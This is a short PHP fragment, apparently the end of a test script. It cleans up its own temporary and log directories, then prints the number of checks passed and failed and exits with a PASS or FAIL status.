foreach (glob($tmp . '/*') ?: [] as $file) {
    if (is_file($file)) {
        @unlink($file);
    }
}
if (is_dir($logsDir)) {
    foreach (glob($logsDir . '/{,.}*', GLOB_BRACE) ?: [] as $file) {
        if (is_file($file)) {
            @unlink($file);
        }
    }
    @rmdir($logsDir);
}
@rmdir($tmp);

echo "\n{$passed} checks, {$failed} failed\n";
echo 'RESULT: ' . ($failed === 0 ? 'PASS' : 'FAIL') . "\n";
exit($failed === 0 ? 0 : 1);
